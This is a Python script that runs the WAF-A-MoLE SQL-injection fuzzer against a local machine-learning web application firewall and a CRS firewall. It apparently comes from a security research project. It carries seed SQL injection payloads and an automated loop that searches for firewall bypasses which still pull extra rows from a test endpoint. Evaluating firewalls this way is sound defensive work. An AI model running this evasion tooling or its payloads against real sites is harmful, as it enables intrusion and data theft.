"""Confidence-guided WAF-A-MoLE driver targeting the local waf-ml service."""
import argparse
import hashlib
import json
import random
import sys
import uuid
from datetime import datetime, timezone
from pathlib import Path
from urllib.error import HTTPError
from urllib.parse import quote
from urllib.request import ProxyHandler, Request, build_opener

HERE = Path(__file__).resolve().parent
REPO_ROOT = HERE.parent.parent
TEMP_DEPS = REPO_ROOT / "temp" / "wafa-deps"
if TEMP_DEPS.is_dir():
    sys.path.insert(0, str(TEMP_DEPS))
sys.path.insert(0, str(HERE))

from wafamole.payloadfuzzer.sqlfuzzer import SqlFuzzer  # noqa: E402

OPENER = build_opener(ProxyHandler({}))
DEFAULT_SEEDS = ["1 OR 1=1", "admin' OR 1=1#"]


def _request(url, method="GET", json_body=None):
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
        "Accept": "application/json",
    }
    data = None
    if json_body is not None:
        data = json.dumps(json_body).encode("utf-8")
        headers["Content-Type"] = "application/json"
    req = Request(url, data=data, headers=headers, method=method)
    try:
        with OPENER.open(req, timeout=10) as response:
            return response.status, response.read().decode("utf-8", errors="replace")
    except HTTPError as error:
        return error.code, error.read().decode("utf-8", errors="replace")
    except Exception as exc:
        return None, type(exc).__name__


def ml_attack_score(payload, ml_port, param_name="id"):
    """Query POST /score with the exact _score_text format used by GET /product."""
    text = f"{param_name}={payload}"
    status, body = _request(
        f"http://127.0.0.1:{ml_port}/score",
        method="POST",
        json_body={"text": text},
    )
    if status != 200:
        raise RuntimeError(f"ML /score returned HTTP {status}: {body[:200]}")
    parsed = json.loads(body)
    scores = parsed["score"]
    if isinstance(scores, dict):
        attack_score = float(scores["sqli"]) + float(scores["xss"])
    else:
        attack_score = float(scores)
    return attack_score, parsed


def check_endpoint_effect(payload, port, reference_id=1):
    """Send payload over HTTP and check whether /product returns non-reference rows."""
    url = f"http://127.0.0.1:{port}/product?id=" + quote(payload, safe="")
    status, body = _request(url)
    if status != 200:
        return False, status, body[:200]
    try:
        parsed = json.loads(body)
        rows = parsed.get("rows", [])
        row_ids = [r.get("id") for r in rows if isinstance(r, dict)]
        effect = any(rid is not None and rid != reference_id for rid in row_ids)
    except Exception:
        effect = False
    return effect, status, body[:200]


def fuzz_seed(seed, ml_port, app_port, crs_port, rounds, size, threshold, rng_seed):
    random.seed(rng_seed)
    seen = {}
    best_score, initial_response = ml_attack_score(seed, ml_port)
    best_payload = seed
    seen[seed] = {"payload": seed, "attack_score": best_score, "round": 0}
    history = [{"round": 0, "best_score": round(best_score, 6), "best_payload": best_payload}]

    for rnd in range(1, rounds + 1):
        if best_score < threshold:
            break
        mutated = set()
        for _ in range(size * 3):
            candidate = SqlFuzzer(best_payload).fuzz()
            if isinstance(candidate, str) and candidate not in seen:
                mutated.add(candidate)
            if len(mutated) >= size:
                break
        if not mutated:
            continue
        scored = []
        for payload in mutated:
            score, _ = ml_attack_score(payload, ml_port)
            seen[payload] = {"payload": payload, "attack_score": score, "round": rnd}
            scored.append((score, payload))
        candidate_score, candidate_payload = min(scored, key=lambda x: x[0])
        if candidate_score < best_score:
            best_score, best_payload = candidate_score, candidate_payload
            history.append({"round": rnd, "best_score": round(best_score, 6), "best_payload": best_payload})

    allowed = [r for r in seen.values() if r["attack_score"] < threshold]
    allowed.sort(key=lambda r: r["attack_score"])

    verified_candidates = []
    for rec in allowed[:20]:
        ml_eff, ml_status, ml_body = check_endpoint_effect(rec["payload"], ml_port)
        app_eff, app_status, _ = check_endpoint_effect(rec["payload"], app_port)
        crs_eff, crs_status, _ = check_endpoint_effect(rec["payload"], crs_port)
        verified_candidates.append({
            **rec,
            "ml_status": ml_status,
            "ml_effect": ml_eff,
            "app_status": app_status,
            "app_effect": app_eff,
            "crs_pl1_status": crs_status,
            "crs_pl1_effect": crs_eff,
            "true_bypass_ml": (ml_status == 200 and ml_eff),
            "true_bypass_hybrid_pl1": (crs_status == 200 and ml_status == 200 and ml_eff),
            "ml_body_excerpt": ml_body,
        })

    true_ml_bypasses = [c for c in verified_candidates if c["true_bypass_ml"]]
    true_hybrid_bypasses = [c for c in verified_candidates if c["true_bypass_hybrid_pl1"]]
    return {
        "seed": seed,
        "ml_model_version": initial_response.get("model_version"),
        "initial_score": seen[seed]["attack_score"],
        "payloads_scored": len(seen),
        "best_score": best_score,
        "best_payload": best_payload,
        "below_threshold_count": len(allowed),
        "true_bypass_ml_count": len(true_ml_bypasses),
        "true_bypass_hybrid_pl1_count": len(true_hybrid_bypasses),
        "history": history,
        "verified_candidates": verified_candidates,
    }


def main():
    parser = argparse.ArgumentParser(description="Confidence-guided WAF-A-MoLE against waf-ml")
    parser.add_argument("--ml-port", type=int, default=8082)
    parser.add_argument("--app-port", type=int, default=8083)
    parser.add_argument("--crs-port", type=int, default=8081)
    parser.add_argument("--rounds", type=int, default=40)
    parser.add_argument("--size", type=int, default=15)
    parser.add_argument("--threshold", type=float, default=0.5)
    parser.add_argument("--seeds", nargs="+", default=DEFAULT_SEEDS)
    parser.add_argument("--out", default="results/raw/wafamole-ml")
    args = parser.parse_args()

    run_id = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ") + "-" + uuid.uuid4().hex[:8]
    out_dir = Path(args.out) / run_id
    out_dir.mkdir(parents=True, exist_ok=True)

    seed_results = []
    for idx, seed in enumerate(args.seeds):
        res = fuzz_seed(
            seed=seed,
            ml_port=args.ml_port,
            app_port=args.app_port,
            crs_port=args.crs_port,
            rounds=args.rounds,
            size=args.size,
            threshold=args.threshold,
            rng_seed=20261208 + idx,
        )
        seed_results.append(res)

    output = {
        "run_id": run_id,
        "tool": "WAF-A-MoLE SqlFuzzer (confidence-guided vs waf-ml)",
        "ml_model_version": next((s.get("ml_model_version") for s in seed_results if s.get("ml_model_version")), None),
        "ml_port": args.ml_port,
        "app_port": args.app_port,
        "crs_port": args.crs_port,
        "rounds": args.rounds,
        "size": args.size,
        "threshold": args.threshold,
        "seeds": seed_results,
        "note": f"Adversarial ML corroboration against served waf-ml ({next((s.get('ml_model_version') for s in seed_results if s.get('ml_model_version')), 'unknown')}). Not merged into frozen 37-case corpus.",
    }
    res_path = out_dir / "results.json"
    res_path.write_text(json.dumps(output, indent=2, ensure_ascii=False), encoding="utf-8")
    sha = hashlib.sha256(res_path.read_bytes()).hexdigest()
    summary = {
        "run_id": run_id,
        "ml_model_version": output["ml_model_version"],
        "sha256_results_json": sha,
        "seeds": [
            {
                "seed": s["seed"],
                "initial_score": round(s["initial_score"], 6),
                "best_score": round(s["best_score"], 6),
                "best_payload": s["best_payload"],
                "payloads_scored": s["payloads_scored"],
                "below_threshold_count": s["below_threshold_count"],
                "true_bypass_ml_count": s["true_bypass_ml_count"],
                "true_bypass_hybrid_pl1_count": s["true_bypass_hybrid_pl1_count"],
            }
            for s in seed_results
        ],
    }
    (out_dir / "summary.json").write_text(json.dumps(summary, indent=2, ensure_ascii=False), encoding="utf-8")
    print(json.dumps(summary, indent=2, ensure_ascii=False))


if __name__ == "__main__":
    main()
